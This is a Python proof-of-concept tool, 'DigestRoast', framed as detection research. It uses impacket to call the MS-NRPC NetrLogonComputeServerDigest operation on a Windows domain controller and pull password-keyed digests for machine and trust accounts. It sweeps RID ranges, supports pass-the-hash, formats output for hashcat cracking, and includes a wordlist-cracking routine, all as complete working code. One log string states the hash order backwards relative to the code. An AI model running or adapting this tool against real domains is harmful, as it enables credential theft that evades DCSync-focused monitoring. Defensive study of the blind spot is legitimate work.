#!/usr/bin/env python3
"""
digestroast.py - DigestRoast PoC (MS-NRPC opnum 24, NetrLogonComputeServerDigest)

Detection-research PoC. Demonstrates that a DC will hand back a password-keyed
MD5 MAC for a machine/trust account over MS-NRPC (\\PIPE\\netlogon) - NOT DRSUAPI.
This is the credential-egress path that DCSync-tuned detection (event 4662 w/
replication GUIDs, MDI "Suspected DCSync") does not watch -> this credential-egress gap.

The primitive is ADMIN-GATED: opnum 24 is guarded by NetpAccessCheck2 with
DesiredAccess 0x10 against the netlogon interface SD, i.e. Builtin\\Administrators
on the DC. So this is NOT an escalation - it is a telemetry-blindspot demo, and
it only yields a crackable MAC (MD5(Message || NThash)) for machine/trust RIDs.

Server-side digest (verified from netlogon.dll NlComputeMd5Digest, which hashes
the 16-byte NThash BEFORE the message - the MS-NRPC prose has the order reversed):
    NewMessageDigest = MD5( NTOWFv1(current_password)  || Message )
    OldMessageDigest = MD5( NTOWFv1(previous_password) || Message )
This is byte-identical to Timeroast legacy (md5(md4(utf16le(pw)) || salt)), so a
captured digest cracks with hashcat -m 31300 as:  $sntp-ms$<digest_hex>$<message_hex>
(the chosen Message is the "salt"). No custom hashcat module needed - DigestRoast
is Timeroast-over-RPC. Admin-gated, so the value is the detection gap, not cracking.

Run from Linux (Kali/attacker box) against a Windows DC. Requires impacket.

Examples:
    # single RID (e.g. the DC machine account)
    python3 digestroast.py example.com/administrator:'Password1'@dc01.example.com --rid 1000
    # sweep machine/trust RIDs
    python3 digestroast.py example.com/administrator:'Password1'@dc01.example.com --sweep 1000-1300
    # pass-the-hash
    python3 digestroast.py example.com/administrator@dc01.example.com --hashes :<nthash> --rid 1000
    # demonstrate crackability of a captured digest against a wordlist (offline)
    python3 digestroast.py ... --rid 1000 --crack words.txt
"""
import argparse
import hashlib
import re
import sys

from impacket.dcerpc.v5 import transport, nrpc
from impacket.dcerpc.v5.dtypes import NULL
from impacket.dcerpc.v5.rpcrt import DCERPCException


def _fixed_to_bytes(arr):
    """Coerce an impacket CHAR_FIXED_16_ARRAY to raw bytes."""
    if isinstance(arr, (bytes, bytearray)):
        return bytes(arr)
    out = bytearray()
    for x in arr:
        out += x if isinstance(x, (bytes, bytearray)) else bytes([x & 0xFF])
    return bytes(out)


def nthash(password):
    """NTOWFv1 = MD4(UTF-16LE(password))."""
    return hashlib.new("md4", password.encode("utf-16-le")).digest()


def server_digest(message, nt_hash):
    """Reproduce the DC's NewMessageDigest: MD5(NThash || Message). Hash first."""
    return hashlib.md5(nt_hash + message).digest()


def connect(target, username, password, domain, lmhash, nthash_hex, use_kerberos, dc_host):
    binding = r"ncacn_np:%s[\PIPE\netlogon]" % target
    rpctransport = transport.DCERPCTransportFactory(binding)
    if hasattr(rpctransport, "set_credentials"):
        rpctransport.set_credentials(username, password, domain,
                                     lmhash or "", nthash_hex or "")
    if use_kerberos:
        rpctransport.set_kerberos(True, kdcHost=dc_host or target)
    dce = rpctransport.get_dce_rpc()
    dce.connect()
    dce.bind(nrpc.MSRPC_UUID_NRPC)
    return dce


def compute_digest(dce, server_name, rid, message):
    """Call opnum 24 for one RID. Returns (status, new16, old16)."""
    request = nrpc.NetrLogonComputeServerDigest()
    request["ServerName"] = ("\\\\%s\x00" % server_name) if server_name else NULL
    request["Rid"] = rid
    try:
        request["Message"] = message
    except Exception:
        request["Message"] = list(message)
    request["MessageSize"] = len(message)
    try:
        resp = dce.request(request)
    except DCERPCException as e:
        # non-zero NTSTATUS surfaces here (e.g. access denied for non-admin)
        return ("EXC:%s" % e, None, None)
    status = resp["ErrorCode"]
    new = _fixed_to_bytes(resp["NewMessageDigest"])
    old = _fixed_to_bytes(resp["OldMessageDigest"])
    return (status, new, old)


def parse_target(t):
    # [domain/]user[:password]@host
    m = re.match(r"(?:(?P<domain>[^/]*)/)?(?P<user>[^:@]*)(?::(?P<pw>.*))?@(?P<host>.*)", t)
    if not m:
        sys.exit("bad target. use [domain/]user[:password]@host")
    return m.group("domain") or "", m.group("user") or "", m.group("pw"), m.group("host")


def main():
    ap = argparse.ArgumentParser(description="DigestRoast PoC (MS-NRPC opnum 24)")
    ap.add_argument("target", help="[domain/]user[:password]@host")
    g = ap.add_mutually_exclusive_group(required=True)
    g.add_argument("--rid", type=lambda x: int(x, 0), help="single RID")
    g.add_argument("--sweep", help="RID range LOW-HIGH, e.g. 1000-1300")
    ap.add_argument("--message", default="DigestRoast", help="message to sign (default: DigestRoast)")
    ap.add_argument("--hashes", help="LMHASH:NTHASH for pass-the-hash")
    ap.add_argument("-k", "--kerberos", action="store_true", help="use Kerberos (ccache in KRB5CCNAME)")
    ap.add_argument("--server-name", help="ServerName arg (default: host)")
    ap.add_argument("--crack", help="wordlist: offline-crack the returned digest (demo)")
    ap.add_argument("-o", "--output", help="write clean hashcat -m 31300 lines to FILE")
    ap.add_argument("--hashes-only", action="store_true",
                    help="print only $sntp-ms$ lines to stdout (log goes to stderr); good for piping")
    ap.add_argument("--pad48", action="store_true",
                    help="right-pad the message to 48 bytes so the output loads in hashcat -m 31300")
    args = ap.parse_args()

    # in --hashes-only mode keep stdout pure for piping; everything chatty goes to stderr
    log = (lambda *a, **k: print(*a, file=sys.stderr, **k)) if args.hashes_only else print
    out_fh = open(args.output, "w", encoding="utf-8") if args.output else None

    domain, user, pw, host = parse_target(args.target)
    if pw is None and not args.hashes and not args.kerberos:
        import getpass
        pw = getpass.getpass("Password: ")
    lm = nt = None
    if args.hashes:
        lm, _, nt = args.hashes.partition(":")
    message = args.message.encode()
    if args.pad48:
        # hashcat -m 31300's salt is the 48-byte NTP response, so it only loads a 48-byte
        # message. Pad (or truncate) to 48 bytes; the DC signs whatever we send.
        message = message[:48].ljust(48, b"\x00")
    server_name = args.server_name or host

    log("[*] DigestRoast -> %s  (MS-NRPC opnum 24, \\PIPE\\netlogon)" % host)
    log("[*] message = %r (%d bytes)" % (message, len(message)))
    if (args.output or args.hashes_only) and len(message) != 48:
        log("[!] message is %d bytes; hashcat -m 31300 only loads a 48-byte message "
            "(its salt is the 48-byte NTP response). Pass --pad48, or a 48-byte --message, "
            "to crack the output." % len(message))
    dce = connect(host, user, pw, domain, lm, nt, args.kerberos, host)
    log("[+] bound to Netlogon as %s\\%s" % (domain or ".", user))

    if args.sweep:
        lo, hi = (int(x, 0) for x in args.sweep.split("-"))
        rids = range(lo, hi + 1)
    else:
        rids = [args.rid]

    hits = []
    for rid in rids:
        status, new, old = compute_digest(dce, server_name, rid, message)
        if new is not None and status == 0:
            # hashcat -m 31300 ($sntp-ms$): digest is MD5(NThash || Message), Message is the salt
            hc = "$sntp-ms$%s$%s" % (new.hex(), message.hex())
            log("[HIT ] RID %-6d new=%s old=%s" % (rid, new.hex(), old.hex()))
            log("        crack: %s   (hashcat -m 31300)" % hc)
            if args.hashes_only:
                print(hc)              # clean stdout, ready to pipe into hashcat
            if out_fh:
                out_fh.write(hc + "\n")
            hits.append((rid, new, old))
        elif not args.sweep:
            log("[MISS] RID %-6d status=%r (not a machine/trust acct, or denied)"
                % (rid, status if new is not None else status))
    if args.sweep:
        log("[*] %d machine/trust RIDs answered (users/krbtgt do not)" % len(hits))
    if out_fh:
        out_fh.close()
        log("[*] wrote %d hashcat -m 31300 line(s) to %s" % (len(hits), args.output))

    if args.crack and hits:
        log("[*] offline crack demo: MD5(message || MD4(utf16le(pw))) vs NewMessageDigest")
        words = [w.rstrip("\n") for w in open(args.crack, encoding="utf-8", errors="ignore")]
        for rid, new, old in hits:
            for w in words:
                if server_digest(message, nthash(w)) == new:
                    log("[CRACK] RID %d  password=%r  (NThash=%s)" % (rid, w, nthash(w).hex()))
                    break
            else:
                log("[----- ] RID %d not in wordlist" % rid)


if __name__ == "__main__":
    main()
